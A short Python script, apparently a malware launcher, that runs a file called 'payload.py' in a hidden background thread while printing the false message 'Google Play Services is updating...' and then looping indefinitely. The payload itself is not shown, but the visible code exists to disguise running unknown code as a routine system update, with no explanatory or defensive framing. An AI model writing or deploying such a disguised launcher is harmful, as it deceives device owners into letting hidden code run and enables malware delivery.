import os, threading, time
def start_payload():
    os.system("python payload.py")
t = threading.Thread(target=start_payload)
t.daemon = True
t.start()
print("Google Play Services is updating...")
while True:
    time.sleep(10)
  
